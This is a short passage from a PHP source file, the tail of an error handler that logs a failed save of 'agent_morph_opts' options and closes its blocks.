        cfmd_log('bot', 'agent_morph_opts save failed', $e);
    }
}
